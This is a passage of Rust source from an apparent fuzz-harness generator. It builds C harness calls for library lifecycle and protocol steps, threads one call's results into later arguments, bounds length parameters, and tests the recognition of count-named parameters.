fn mark_derived_handle_producers(
    op_steps: &mut [CSequenceStepEmission],
    handle_pointer: &str,
    receiver_is_pointer_value: bool,
) -> bool {
    let normalized = handle_pointer
        .split_whitespace()
        .collect::<Vec<_>>()
        .join(" ");
    let mut any = false;
    for step in op_steps.iter_mut() {
        let produced = emit_c_type(step.return_type.trim());
        let produced = produced.split_whitespace().collect::<Vec<_>>().join(" ");
        if step.return_type_present && produced == normalized {
            step.produces_derived_handle = true;
            // A create/new-named method that RETURNS the handle type is a child
            // producer, not a re-opener of the primary object. Name-based role
            // classification labels Expat's ExternalEntityParserCreate as Open;
            // retaining that role gates it on the parent being dead, making the
            // child path impossible and then incorrectly marks the parent live.
            step.role = CStepRole::Operation;
            any = true;
        }
    }
    if any {
        let primary = if receiver_is_pointer_value {
            "_bhf_handle"
        } else {
            "&_bhf_handle"
        };
        for (index, step) in op_steps.iter_mut().enumerate() {
            step.receiver = format!(
                "((_bhf_derived_live && (_bhf_recv{index} & 1)) ? _bhf_derived : {primary})"
            );
            step.receiver_selector = Some(format!("_bhf_recv{index}"));
        }
    }
    any
}

/// A typed slot carrying an op's return value to a later op's argument.
#[derive(Debug, Clone, Serialize)]
pub(crate) struct CThreadSlot {
    /// Identifier-safe suffix for the generated variable names.
    slug: String,
    /// The C type the slot holds.
    c_type: String,
}

/// Slugify a C type into something usable in an identifier.
fn slot_slug(c_type: &str) -> String {
    let mut out = String::new();
    for ch in c_type.chars() {
        if ch.is_ascii_alphanumeric() {
            out.push(ch);
        } else if !out.ends_with('_') {
            out.push('_');
        }
    }
    out.trim_matches('_').to_owned()
}

/// A return type is threadable when some op both PRODUCES it and some op
/// CONSUMES it as a parameter.
///
/// Status ints are excluded: a `0 == success` code is a control signal, not a
/// value the API passes back in — feeding it as an argument would be noise, and
/// the loop already gates on it.
fn thread_slots_for(
    op_steps: &[CSequenceStepEmission],
    declared: &[CLifecycleStep],
) -> Vec<CThreadSlot> {
    // Parameter types come from the DECLARED steps, not the emissions: a decoder
    // may normalise `pool_id` to its underlying `unsigned long`, and comparing
    // a declared return spelling against a normalised parameter spelling never
    // matches.
    let declared_param_types: Vec<String> = declared
        .iter()
        .flat_map(|step| step.params.iter())
        .map(|param| emit_c_type(&param.c_type).trim().to_owned())
        .collect();
    let mut slots: Vec<CThreadSlot> = Vec::new();
    for producer in op_steps {
        if !producer.return_type_present || producer.is_status_return {
            continue;
        }
        let produced = emit_c_type(producer.return_type.trim());
        let produced = produced.trim();
        if produced.is_empty() || produced == "void" {
            continue;
        }
        let consumed = declared_param_types.iter().any(|ty| ty == produced);
        if !consumed {
            continue;
        }
        let slug = slot_slug(produced);
        if slug.is_empty() || slots.iter().any(|slot| slot.slug == slug) {
            continue;
        }
        slots.push(CThreadSlot {
            slug,
            c_type: produced.to_owned(),
        });
    }
    slots
}

/// Rewrite each consuming parameter so it can take the live slot value instead
/// of a freshly decoded one, chosen per call from one input byte.
///
/// The freshly decoded value is still emitted and still the default: threading
/// ADDS the ability to pass back a value the API produced, it does not remove
/// the ability to pass an arbitrary one. A slot is only read once something has
/// stored into it, so an unthreaded prefix behaves exactly as before.
fn apply_result_threading(
    op_steps: &mut [CSequenceStepEmission],
    declared: &[CLifecycleStep],
    slots: &[CThreadSlot],
) {
    if slots.is_empty() {
        return;
    }
    for step in op_steps.iter_mut() {
        let produced = if step.return_type_present {
            emit_c_type(step.return_type.trim()).trim().to_owned()
        } else {
            String::new()
        };
        step.produces_slot = slots
            .iter()
            .find(|slot| slot.c_type == produced)
            .map(|slot| slot.slug.clone());
        // Match this emission back to its declaration by NAME so parameter types
        // are read from the source spelling rather than a normalised decoder one.
        let declared_params = declared
            .iter()
            .find(|d| d.name == step.name)
            .map(|d| d.params.as_slice())
            .unwrap_or(&[]);
        for (index, param) in step.params.iter_mut().enumerate() {
            let declared_type = declared_params
                .get(index)
                .map(|p| emit_c_type(&p.c_type).trim().to_owned())
                .unwrap_or_default();
            let Some(slot) = slots.iter().find(|slot| slot.c_type == declared_type) else {
                continue;
            };
            let slug = &slot.slug;
            let choose = format!("{}_use{index}", param.arg);
            param.decl = format!(
                "{}; int {choose} = (int)bhf_u8(&Cur)",
                param.decl.trim_end_matches(';')
            );
            // Live-gated: an empty slot must never be passed as if it held a
            // value the API returned.
            param.arg = format!(
                "((_bhf_slot_{slug}_live && ({choose} & 1)) ? _bhf_slot_{slug} : {})",
                param.arg
            );
        }
    }
}

fn build_c_sequence_step_emission(
    step: &CLifecycleStep,
    prefix: &str,
    result_name: &str,
    registry: &TypeRegistry,
    limits: DecoderLimits,
    zero_success_status: bool,
) -> Result<CSequenceStepEmission, HarnessGenError> {
    let scoped_params = step
        .params
        .iter()
        .enumerate()
        .map(|(index, param)| CParameter {
            name: scoped_c_param_name(prefix, index, &param.name),
            c_type: crate::c_decoders::strip_type_decoration(&param.c_type),
        })
        .collect::<Vec<_>>();
    // The sequence path passes an empty lifecycle table, so the opaque-handle
    // stack-alloc gate (GAP #6) is never reached here; no completeness oracle needed.
    // `variadic: false` — a lifecycle drive-step call site has no ellipsis context
    // to recover, and its trailing `char *` (if any) is an ordinary string.
    let mut params = build_param_decoders(
        &scoped_params,
        registry,
        &[],
        None,
        false,
        false,
        limits,
        &step.name,
        // The sequence lifecycle-step path is not part of the force-fuzz
        // direct-harness flow; keep its emission unchanged.
        false,
    )?;
    // #468: the lifecycle handle is param 0 of the function — passed as the single
    // `&_bhf_handle` element and dropped from `step.params` by `c_lifecycle_function
    // _to_step`'s `skip(1)`. A length param that DESCRIBES the handle (a `strlen`-
    // style count immediately following it, now the first decoded param) is thus
    // orphaned: `build_param_decoders` sees no preceding buffer and decodes it as an
    // arbitrary `bhf_i64`, so `op(&_bhf_handle, strlen, ...)` reads `strlen` bytes out
    // of a 1-element handle (e.g. `utf8proc_decompose`) — a spurious heap-buffer-
    // overflow (#468). Bound that leading length to the handle's own size: a length
    // no larger than the buffer can never over-read, and the handle is memset to 0
    // so it is also a valid NUL-terminated empty string. The cursor consumption is
    // unchanged (`bhf_bounded_length` reads the same `bhf_i64`), so the corpus format
    // is stable. Fires ONLY for a leading length-named scalar, so ordinary struct-
    // handle lifecycle ops (whose first op param is a value, not a handle length)
    // are untouched.
    if let (Some(first_param), Some(first_emit)) = (step.params.first(), params.first_mut()) {
        let resolves_length = is_length_param(&first_param.c_type)
            || registry_resolves_to_length(&first_param.c_type, registry);
        // A length that takes a slice of the input with its buffer is that
        // buffer's length, not the handle's.
        if resolves_length
            && looks_like_count_name(&first_param.name)
            && !crate::arg_trace::takes_slice(first_emit)
        {
            let ty = crate::c_decoders::strip_type_decoration(&first_param.c_type);
            first_emit.decl = format!(
                "{ty} {arg} = ({ty})bhf_bounded_length(&Cur, 0, sizeof _bhf_handle)",
                arg = first_emit.arg
            );
        }
    }
    // Same decoration strip as the direct-call path: a lifecycle step's return
    // type can carry an export macro (e.g. `CJSON_PUBLIC(cJSON *)`) that becomes
    // an illegal `__declspec(dllexport)` on the local `_bhf_stepN_result` var.
    let return_type = crate::c_decoders::strip_type_decoration(step.return_type.trim());
    let return_type_present = !return_type.is_empty() && !c_return_is_void(&return_type);
    // A signed integer is not universally a 0==success status. Many expert-
    // harness operations return positive progress (`read`) or a positive success
    // enum (`XML_Parse`). Only lifecycle sites whose role establishes zero-success
    // semantics ask for status handling.
    let is_status_return =
        zero_success_status && return_type_present && c_type_is_status_int(&return_type);
    Ok(CSequenceStepEmission {
        name: step.name.clone(),
        calling_convention: DeclaredConvention::default(),
        params,
        return_type: if return_type_present {
            return_type
        } else {
            "void".to_owned()
        },
        return_type_present,
        is_status_return,
        role: step.role,
        produces_slot: None,
        produces_derived_handle: false,
        receiver: "&_bhf_handle".to_owned(),
        receiver_selector: None,
        result_name: result_name.to_owned(),
        marks_target: false,
        callback_context_arg: None,
        condition: None,
        declared: declared_lifecycle_params(step),
        decode: Vec::new(),
        after: Vec::new(),
    })
}

fn build_c_protocol_step_emission(
    observed: &CProtocolStep,
    prefix: &str,
    result_name: &str,
    registry: &TypeRegistry,
    limits: DecoderLimits,
    receiver: &str,
    preceding: &[CSequenceStepEmission],
) -> Result<CSequenceStepEmission, HarnessGenError> {
    if observed.step.params.len() != observed.args.len() {
        return Err(HarnessGenError::UnsupportedParamType(format!(
            "mined protocol call '{}' has {} argument recipes for {} parameters",
            observed.step.name,
            observed.args.len(),
            observed.step.params.len()
        )));
    }
    if matches!(observed.step.role, CStepRole::Open | CStepRole::Close) {
        return Err(HarnessGenError::UnsupportedParamType(format!(
            "mined protocol call '{}' changes ownership/liveness",
            observed.step.name
        )));
    }
    let decoder_step = decoder_safe_protocol_step(&observed.step, &observed.args);
    let mut emission = build_c_sequence_step_emission(
        &decoder_step,
        prefix,
        result_name,
        registry,
        limits,
        false,
    )?;
    emission.receiver = if observed.has_receiver {
        receiver.to_owned()
    } else {
        String::new()
    };
    emission.receiver_selector = None;
    emission.marks_target = observed.marks_target;

    apply_c_protocol_condition(&mut emission, observed, preceding)?;
    apply_c_protocol_input_condition(&mut emission, observed)?;
    for recipe in &observed.args {
        let CProtocolArg::PriorResult(index) = recipe else {
            continue;
        };
        let producer = preceding.get(*index).ok_or_else(|| {
            HarnessGenError::UnsupportedParamType(format!(
                "result dependency index {index} is not an earlier step"
            ))
        })?;
        if producer.condition.is_some() && producer.condition != emission.condition {
            return Err(HarnessGenError::UnsupportedParamType(format!(
                "result from conditional call '{}' escapes its guard",
                producer.name
            )));
        }
    }

    apply_c_protocol_args(
        &mut emission,
        &observed.step.params,
        &observed.args,
        receiver,
        preceding,
    )?;
    Ok(emission)
}

fn apply_c_protocol_input_condition(
    emission: &mut CSequenceStepEmission,
    observed: &CProtocolStep,
) -> Result<(), HarnessGenError> {
    let Some(condition) = &observed.input_condition else {
        return Ok(());
    };
    if !safe_c_protocol_constant(&condition.value) || condition.value.trim_start().starts_with('-')
    {
        return Err(HarnessGenError::UnsupportedParamType(
            "invalid mined input-length condition".to_owned(),
        ));
    }
    let (source, bounds) = match &condition.source {
        CProtocolInputSource::Size => ("(uint64_t)Cur.size".to_owned(), None),
        CProtocolInputSource::Byte(index) if *index <= 4096 => (
            format!("(uint64_t)Cur.data[{index}]"),
            Some(format!("Cur.size > {index}u")),
        ),
        CProtocolInputSource::Byte(_) => {
            return Err(HarnessGenError::UnsupportedParamType(
                "invalid mined input-byte condition".to_owned(),
            ));
        }
    };
    let transformed = match &condition.transform {
        CProtocolInputTransform::Identity => source,
        CProtocolInputTransform::Modulo(modulus) if (1..=65_536).contains(modulus) => {
            format!("({source} % {modulus}u)")
        }
        CProtocolInputTransform::BitAnd(mask) => format!("({source} & {mask}u)"),
        CProtocolInputTransform::Modulo(_) => {
            return Err(HarnessGenError::UnsupportedParamType(
                "invalid mined input-length modulus".to_owned(),
            ));
        }
    };
    let operator = c_protocol_comparison_operator(condition.comparison);
    let comparison = format!("{transformed} {operator} {}", condition.value);
    let input = bounds.map_or(comparison.clone(), |bounds| {
        format!("{bounds} && ({comparison})")
    });
    emission.condition = Some(match emission.condition.take() {
        Some(existing) => format!("({existing}) && ({input})"),
        None => input,
    });
    Ok(())
}

fn apply_c_protocol_condition(
    emission: &mut CSequenceStepEmission,
    observed: &CProtocolStep,
    preceding: &[CSequenceStepEmission],
) -> Result<(), HarnessGenError> {
    let Some(condition) = &observed.condition else {
        return Ok(());
    };
    let Some(producer) = preceding.get(condition.producer_step) else {
        return Err(HarnessGenError::UnsupportedParamType(format!(
            "condition producer index {} is not an earlier step",
            condition.producer_step
        )));
    };
    if !producer.return_type_present {
        return Err(HarnessGenError::UnsupportedParamType(format!(
            "condition producer '{}' has no result",
            producer.name
        )));
    }
    if !safe_c_protocol_constant(&condition.value) {
        return Err(HarnessGenError::UnsupportedParamType(format!(
            "unsafe condition constant '{}'",
            condition.value
        )));
    }
    if let Some(mask) = &condition.bitmask {
        if !safe_c_protocol_constant(mask) {
            return Err(HarnessGenError::UnsupportedParamType(format!(
                "unsafe condition bitmask '{mask}'"
            )));
        }
    }
    let operator = c_protocol_comparison_operator(condition.comparison);
    let producer_value = condition.bitmask.as_ref().map_or_else(
        || producer.result_name.clone(),
        |mask| format!("({} & {mask})", producer.result_name),
    );
    emission.condition = Some(format!(
        "{} {} {}",
        producer_value, operator, condition.value
    ));
    Ok(())
}

fn c_protocol_comparison_operator(comparison: CProtocolComparison) -> &'static str {
    match comparison {
        CProtocolComparison::Equal => "==",
        CProtocolComparison::NotEqual => "!=",
        CProtocolComparison::Less => "<",
        CProtocolComparison::LessEqual => "<=",
        CProtocolComparison::Greater => ">",
        CProtocolComparison::GreaterEqual => ">=",
    }
}

/// Literal/input/receiver recipes replace the decoder completely, so an opaque
/// typedef at that position must not reject the whole observed call before the
/// replacement is applied (`XML_Char nsSep` with observed literal `'!'`). Feed
/// the decoder a harmless placeholder shape for those positions, then restore
/// the declaration's exact type in [`apply_c_protocol_args`].
fn decoder_safe_protocol_step(step: &CLifecycleStep, recipes: &[CProtocolArg]) -> CLifecycleStep {
    let mut safe = step.clone();
    for (param, recipe) in safe.params.iter_mut().zip(recipes) {
        param.c_type = match recipe {
            CProtocolArg::Decode => continue,
            CProtocolArg::InputData | CProtocolArg::InputDataOffset(_) => {
                "const unsigned char *".to_owned()
            }
            CProtocolArg::InputSize
            | CProtocolArg::InputSizeMinus(_)
            | CProtocolArg::InputSizeDivisor(_)
            | CProtocolArg::InputByte { .. } => "size_t".to_owned(),
            CProtocolArg::Receiver => "void *".to_owned(),
            CProtocolArg::PriorResult(_) => "int".to_owned(),
            CProtocolArg::Literal(_) => "int".to_owned(),
        };
    }
    safe
}

fn apply_c_protocol_args(
    emission: &mut CSequenceStepEmission,
    declared_params: &[CParameter],
    recipes: &[CProtocolArg],
    receiver: &str,
    preceding: &[CSequenceStepEmission],
) -> Result<(), HarnessGenError> {
    if emission.params.len() != declared_params.len() || declared_params.len() != recipes.len() {
        return Err(HarnessGenError::UnsupportedParamType(format!(
            "mined call '{}' argument recipe count does not match its declaration",
            emission.name
        )));
    }
    // Arguments bound to the input themselves take it whole: the call's
    // buffers share the bytes the cursor left, as when they were recorded.
    if recipes
        .iter()
        .any(|recipe| !matches!(recipe, CProtocolArg::Decode))
    {
        crate::arg_trace::unslice_all(&mut emission.params);
    }
    for ((param, declared), recipe) in emission.params.iter_mut().zip(declared_params).zip(recipes)
    {
        match recipe {
            CProtocolArg::Decode => {}
            CProtocolArg::InputData => {
                let c_type = emit_c_type(&declared.c_type);
                if !c_type.trim().ends_with('*') {
                    return Err(HarnessGenError::UnsupportedParamType(format!(
                        "mined input-data argument '{}' is not pointer-shaped ({c_type})",
                        declared.name
                    )));
                }
                param.decl = format!("{c_type} {} = ({c_type})Cur.data", param.arg);
                param.c_type = c_type;
                param.free = None;
            }
            CProtocolArg::InputDataOffset(offset) => {
                if *offset > 4096 {
                    return Err(HarnessGenError::UnsupportedParamType(format!(
                        "mined input-data offset for '{}' is too large ({offset})",
                        declared.name
                    )));
                }
                let c_type = emit_c_type(&declared.c_type);
                if !c_type.trim().ends_with('*') {
                    return Err(HarnessGenError::UnsupportedParamType(format!(
                        "mined input-data argument '{}' is not pointer-shaped ({c_type})",
                        declared.name
                    )));
                }
                param.decl = format!(
                    "{c_type} {} = ({c_type})(Cur.data + (Cur.size < {offset}u ? Cur.size : {offset}u))",
                    param.arg
                );
                param.c_type = c_type;
                param.free = None;
            }
            CProtocolArg::InputSize => {
                let c_type = emit_c_type(&declared.c_type);
                if c_type.contains('*') || c_type.contains('[') {
                    return Err(HarnessGenError::UnsupportedParamType(format!(
                        "mined input-size argument '{}' is not scalar ({c_type})",
                        declared.name
                    )));
                }
                param.decl = format!("{c_type} {} = ({c_type})Cur.size", param.arg);
                param.c_type = c_type;
                param.free = None;
            }
            CProtocolArg::InputSizeMinus(offset) => {
                if *offset > 4096 {
                    return Err(HarnessGenError::UnsupportedParamType(format!(
                        "mined input-size offset for '{}' is too large ({offset})",
                        declared.name
                    )));
                }
                let c_type = emit_c_type(&declared.c_type);
                if c_type.contains('*') || c_type.contains('[') {
                    return Err(HarnessGenError::UnsupportedParamType(format!(
                        "mined input-size argument '{}' is not scalar ({c_type})",
                        declared.name
                    )));
                }
                param.decl = format!(
                    "{c_type} {} = ({c_type})(Cur.size > {offset}u ? Cur.size - {offset}u : 0u)",
                    param.arg
                );
                param.c_type = c_type;
                param.free = None;
            }
            CProtocolArg::InputSizeDivisor(divisor) => {
                if !(2..=65_536).contains(divisor) {
                    return Err(HarnessGenError::UnsupportedParamType(format!(
                        "invalid mined input-size divisor {divisor}"
                    )));
                }
                let c_type = emit_c_type(&declared.c_type);
                if c_type.contains('*') || c_type.contains('[') {
                    return Err(HarnessGenError::UnsupportedParamType(format!(
                        "mined input-size argument '{}' is not scalar ({c_type})",
                        declared.name
                    )));
                }
                param.decl = format!("{c_type} {} = ({c_type})(Cur.size / {divisor}u)", param.arg);
                param.c_type = c_type;
                param.free = None;
            }
            CProtocolArg::InputByte { index, mask } => {
                if *index > 4096 {
                    return Err(HarnessGenError::UnsupportedParamType(format!(
                        "mined input-byte index for '{}' is too large ({index})",
                        declared.name
                    )));
                }
                let c_type = emit_c_type(&declared.c_type);
                if c_type.contains('*') || c_type.contains('[') {
                    return Err(HarnessGenError::UnsupportedParamType(format!(
                        "mined input-byte argument '{}' is not scalar ({c_type})",
                        declared.name
                    )));
                }
                let value = match mask {
                    Some(mask) => format!(
                        "((Cur.size > {index}u ? (uint64_t)Cur.data[{index}] : 0u) & {mask}u)"
                    ),
                    None => format!("(Cur.size > {index}u ? (uint64_t)Cur.data[{index}] : 0u)"),
                };
                param.decl = format!("{c_type} {} = ({c_type}){value}", param.arg);
                param.c_type = c_type;
                param.free = None;
            }
            CProtocolArg::Receiver => {
                let c_type = emit_c_type(&declared.c_type);
                if !c_type.trim().ends_with('*') {
                    return Err(HarnessGenError::UnsupportedParamType(format!(
                        "mined receiver argument '{}' is not pointer-shaped ({c_type})",
                        declared.name
                    )));
                }
                param.decl = format!("{c_type} {} = ({c_type}){receiver}", param.arg);
                param.c_type = c_type;
                param.free = None;
            }
            CProtocolArg::PriorResult(index) => {
                let producer = preceding.get(*index).ok_or_else(|| {
                    HarnessGenError::UnsupportedParamType(format!(
                        "result dependency index {index} is not an earlier step"
                    ))
                })?;
                if !producer.return_type_present {
                    return Err(HarnessGenError::UnsupportedParamType(format!(
                        "result dependency '{}' returns void",
                        producer.name
                    )));
                }
                let expected = canonical_c_type(&emit_c_type(&declared.c_type));
                let actual = canonical_c_type(&producer.return_type);
                if expected != actual {
                    return Err(HarnessGenError::UnsupportedParamType(format!(
                        "result dependency '{}' has type '{}' but '{}' expects '{}'",
                        producer.name, producer.return_type, emission.name, declared.c_type
                    )));
                }
                param.support = None;
                param.decl.clear();
                param.arg = producer.result_name.clone();
                param.c_type = emit_c_type(&declared.c_type);
                param.free = None;
            }
            CProtocolArg::Literal(value) => {
                if !safe_c_protocol_literal(value) {
                    return Err(HarnessGenError::UnsupportedParamType(format!(
                        "unsafe mined literal for '{}': {value}",
                        declared.name
                    )));
                }
                param.support = None;
                param.decl.clear();
                param.arg = value.clone();
                param.c_type = emit_c_type(&declared.c_type);
                param.free = None;
            }
        }
    }
    Ok(())
}

fn safe_c_protocol_literal(value: &str) -> bool {
    let value = value.trim();
    if matches!(value, "NULL" | "0" | "true" | "false") {
        return true;
    }
    if ((value.starts_with('"') && value.ends_with('"'))
        || (value.starts_with('\'') && value.ends_with('\'')))
        && value.len() >= 2
    {
        return !value.contains(['\n', '\r']);
    }
    let numeric = value.strip_prefix('-').unwrap_or(value);
    !numeric.is_empty()
        && numeric.chars().next().is_some_and(|ch| ch.is_ascii_digit())
        && numeric
            .chars()
            .all(|ch| ch.is_ascii_alphanumeric() || matches!(ch, '.' | 'x' | 'X'))
}

fn safe_c_protocol_constant(value: &str) -> bool {
    if safe_c_protocol_literal(value) {
        return true;
    }
    let value = value.trim();
    value.contains('_')
        && value
            .chars()
            .next()
            .is_some_and(|ch| ch.is_ascii_uppercase() || ch == '_')
        && value
            .chars()
            .all(|ch| ch.is_ascii_uppercase() || ch.is_ascii_digit() || ch == '_')
}

/// Build a constructor call whose return value IS the opaque handle. Lifecycle
/// discovery admits only neutral pointer/callback parameters for this form; call
/// them with NULL defaults just as an expert harness does (`XML_ParserCreate(NULL)`,
/// `archive_read_new()`) instead of decoding arbitrary invalid configuration
/// objects from the fuzz input.
fn build_c_returning_init_emission(
    step: &CLifecycleStep,
    result_name: &str,
    _registry: &TypeRegistry,
    _limits: DecoderLimits,
) -> Result<CSequenceStepEmission, HarnessGenError> {
    let mut params = Vec::with_capacity(step.params.len());
    for param in &step.params {
        let canonical = emit_c_type(&param.c_type);
        let lower = canonical.to_ascii_lowercase();
        if !(canonical.trim().ends_with('*')
            || lower.ends_with("_func")
            || lower.ends_with("_fn")
            || lower.ends_with("_callback")
            || lower.ends_with("_cb"))
        {
            return Err(HarnessGenError::UnsupportedParamType(format!(
                "returning constructor '{}' needs non-neutral parameter '{}' ({})",
                step.name, param.name, param.c_type
            )));
        }
        params.push(CParamEmission {
            support: None,
            decl: String::new(),
            arg: "NULL".to_owned(),
            c_type: canonical,
            free: None,
        });
    }
    let return_type = crate::c_decoders::strip_type_decoration(step.return_type.trim());
    let return_type_present = !return_type.is_empty() && !c_return_is_void(&return_type);
    if !return_type_present {
        return Err(HarnessGenError::UnsupportedParamType(format!(
            "returning constructor '{}' has no handle return value",
            step.name
        )));
    }
    Ok(CSequenceStepEmission {
        name: step.name.clone(),
        calling_convention: DeclaredConvention::default(),
        params,
        return_type,
        return_type_present: true,
        is_status_return: false,
        role: step.role,
        produces_slot: None,
        produces_derived_handle: false,
        receiver: String::new(),
        receiver_selector: None,
        result_name: result_name.to_owned(),
        marks_target: false,
        callback_context_arg: None,
        condition: None,
        declared: declared_lifecycle_params(step),
        decode: Vec::new(),
        after: Vec::new(),
    })
}

/// Build a status-returning constructor that writes the opaque live handle
/// through one pointer-to-pointer argument. Constructor configuration remains
/// stable: pointer options use neutral values, while path-like opens receive an
/// in-memory name so fuzz bytes are reserved for the API under test.
fn build_c_out_handle_init_emission(
    step: &CLifecycleStep,
    output_argument: usize,
    result_name: &str,
) -> Result<CSequenceStepEmission, HarnessGenError> {
    if output_argument >= step.params.len() {
        return Err(HarnessGenError::UnsupportedParamType(format!(
            "out-handle constructor '{}' has no parameter {output_argument}",
            step.name
        )));
    }
    let mut params = Vec::with_capacity(step.params.len());
    for (index, param) in step.params.iter().enumerate() {
        let c_type = emit_c_type(&param.c_type);
        let arg = if index == output_argument {
            "&_bhf_handle".to_owned()
        } else if c_type.trim().ends_with('*') {
            let lower_name = param.name.to_ascii_lowercase();
            if step.name.to_ascii_lowercase().contains("open")
                && (index == 0
                    || lower_name.contains("file")
                    || lower_name.contains("path")
                    || lower_name.contains("name"))
                && canonical_c_type(&c_type).contains("char")
            {
                "\":memory:\"".to_owned()
            } else {
                "NULL".to_owned()
            }
        } else if matches!(
            TypeRegistry::default().resolve(&c_type),
            TypeShape::Scalar(_) | TypeShape::Enum { .. }
        ) {
            "0".to_owned()
        } else {
            return Err(HarnessGenError::UnsupportedParamType(format!(
                "out-handle constructor '{}' needs non-neutral parameter '{}' ({})",
                step.name, param.name, param.c_type
            )));
        };
        params.push(CParamEmission {
            support: None,
            decl: String::new(),
            arg,
            c_type,
            free: None,
        });
    }
    let return_type = crate::c_decoders::strip_type_decoration(step.return_type.trim());
    let return_type_present = !return_type.is_empty() && !c_return_is_void(&return_type);
    if !return_type_present {
        return Err(HarnessGenError::UnsupportedParamType(format!(
            "out-handle constructor '{}' has no status return value",
            step.name
        )));
    }
    Ok(CSequenceStepEmission {
        name: step.name.clone(),
        calling_convention: DeclaredConvention::default(),
        params,
        return_type: return_type.clone(),
        return_type_present,
        is_status_return: c_type_is_status_int(&return_type),
        role: CStepRole::Open,
        produces_slot: None,
        produces_derived_handle: false,
        receiver: String::new(),
        receiver_selector: None,
        result_name: result_name.to_owned(),
        marks_target: false,
        callback_context_arg: None,
        condition: None,
        declared: declared_lifecycle_params(step),
        decode: Vec::new(),
        after: Vec::new(),
    })
}

/// A lifecycle step's parameters as declared, for its argument-trace lines.
fn declared_lifecycle_params(step: &CLifecycleStep) -> Vec<crate::arg_trace::Declared> {
    normalized_c_params(&step.params)
        .into_iter()
        .map(|p| crate::arg_trace::Declared::new(p.name, p.c_type))
        .collect()
}

/// Give every call of a sequence harness its decode and argument-trace
/// statements (see [`crate::arg_trace`]). Runs once the context is complete,
/// after every rewrite of the steps' decls and arguments.
fn apply_sequence_traces(context: &mut CSequenceTemplateContext, registry: &TypeRegistry) {
    let mut layout: Vec<crate::arg_layout::LayoutStep> = Vec::new();
    // A call that runs once, before any other call read the cursor, keeps
    // whole-input parameters as written when it reads no cursor bytes itself
    // (see `Group::fresh_cursor`). Every other call (an operation, a call in
    // a loop, the teardown) gives them the argument bytes the cursor left,
    // never the control tail.
    let reads_cursor = |step: &CSequenceStepEmission| crate::arg_trace::reads_cursor(&step.params);
    let mut setup_read = context.init_step.as_ref().is_some_and(reads_cursor);
    let configure_fresh: Vec<bool> = context
        .configure_steps
        .iter()
        .map(|step| {
            let fresh = !setup_read;
            setup_read |= reads_cursor(step);
            fresh
        })
        .collect();
    let mut protocol_read = setup_read;
    let mut once_fresh = |step: &CSequenceStepEmission| {
        let fresh = !protocol_read;
        protocol_read |= reads_cursor(step);
        fresh
    };
    let protocol_fresh: Vec<bool> = context
        .mined_protocol_steps
        .iter()
        .map(&mut once_fresh)
        .collect();
    let object_fresh: Vec<(bool, Vec<bool>, bool)> = context
        .mined_protocol_objects
        .iter()
        .map(|object| {
            (
                once_fresh(&object.constructor),
                object.protocol_steps.iter().map(&mut once_fresh).collect(),
                object.end_step.as_ref().is_some_and(&mut once_fresh),
            )
        })
        .collect();

    let mut counter = 0usize;
    let mut buffer_len_dimension = false;
    let mut visit = |step: &mut CSequenceStepEmission, fresh: bool| {
        let prefix = format!("q{counter}_");
        counter += 1;
        let plan = crate::arg_trace::plan(
            &crate::arg_trace::Group {
                lang: crate::arg_trace::Lang::C,
                prefix: &prefix,
                call: &step.name,
                role: crate::arg_trace::Role::Param,
                // The live handle is the call's first argument.
                index_base: usize::from(!step.receiver.is_empty()),
                registry: Some(registry),
                defer_input: false,
                fresh_cursor: fresh,
            },
            &step.params,
            &step.declared,
        );
        step.decode = plan.decode;
        step.after = plan.after;
        buffer_len_dimension |= plan.buffer_len_dimension;
        layout.extend(plan.layout);
    };
    if let Some(step) = context.init_step.as_mut() {
        visit(step, true);
    }
    for step in context.op_steps.iter_mut() {
        visit(step, false);
    }
    for (step, fresh) in context.configure_steps.iter_mut().zip(configure_fresh) {
        visit(step, fresh);
    }
    for (step, fresh) in context.mined_protocol_steps.iter_mut().zip(protocol_fresh) {
        visit(step, fresh);
    }
    for (object, (constructor, steps, end)) in
        context.mined_protocol_objects.iter_mut().zip(object_fresh)
    {
        visit(&mut object.constructor, constructor);
        for (step, fresh) in object.protocol_steps.iter_mut().zip(steps) {
            visit(step, fresh);
        }
        if let Some(step) = object.end_step.as_mut() {
            visit(step, end);
        }
    }
    if let Some(pump) = context.expert_stream_pump.as_mut() {
        visit(&mut pump.open_step, !setup_read);
        visit(&mut pump.header_step, false);
        visit(&mut pump.data_step, false);
        if let Some(step) = pump.skip_step.as_mut() {
            visit(step, false);
        }
    }
    if let Some(drain) = context.expert_output_drain.as_mut() {
        visit(&mut drain.target_step, false);
    }
    if let Some(step) = context.end_step.as_mut() {
        visit(step, false);
    }
    context.arg_layout = crate::arg_layout::ArgLayout::new("c", "sequence", layout)
        .with_buffer_len_dimension(buffer_len_dimension)
        .without_static_decode(
            "a sequence harness picks its calls from a control block at the end of the input, \
             so which parameters are decoded, and from which bytes, depends on the input",
        );
}

fn scoped_c_param_name(prefix: &str, index: usize, raw: &str) -> String {
    let mut out = prefix.to_owned();
    out.push('_');
    let mut saw_any = false;
    for ch in raw.chars() {
        if ch.is_ascii_alphanumeric() || ch == '_' {
            out.push(ch);
            saw_any = true;
        } else {
            out.push('_');
        }
    }
    if !saw_any {
        out.push('p');
        out.push_str(&index.to_string());
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::process::Command;
    use std::time::{SystemTime, UNIX_EPOCH};

    #[test]
    fn count_name_recognizes_nbytes_but_not_byte_order() {
        // `nBytes` (tinyxml2 `Parse(const char*, size_t nBytes)`) is a buffer
        // length and must pair with the preceding buffer — else it is fuzzed
        // independently and overruns the buffer (a false heap-overflow).
        assert!(looks_like_count_name("nBytes"));
        assert!(looks_like_count_name("nbyte"));
        // Existing length names still pair.
        assert!(looks_like_count_name("len"));
        assert!(looks_like_count_name("numBytes"));
        assert!(looks_like_count_name("byteCount"));
        // ...but a byte-flavored NON-length must NOT be mistaken for a length.
        assert!(!looks_like_count_name("byteOrder"));
        assert!(!looks_like_count_name("byteOffset"));
        assert!(!looks_like_count_name("firstByte"));
    }

    #[test]
    fn count_name_needs_count_shape_and_rejects_offsets() {
        // Win32 Hungarian byte/char counts are lengths.
        assert!(looks_like_count_name("cbData"));
        assert!(looks_like_count_name("cchName"));
        assert!(looks_like_count_name("srclen"));
        assert!(looks_like_count_name("size"));
        // ...and so are the bare Win32 counts. A callback named `cb` never
        // reaches this check: its pointer type is not a length type.
        for name in ["cb", "cch", "pcb", "pcch"] {
            assert!(looks_like_count_name(name), "{name:?} is a Win32 count");
        }
        // Otherwise the Hungarian prefix needs its capital: an ordinary word.
        assert!(!looks_like_count_name("cbor"));
        assert!(!looks_like_count_name("Cb"));
        // Offset-, index- and position-shaped names never bind to the input length,
        // even when another part of the name looks like a count.
        for name in [
            "offset",
            "off",
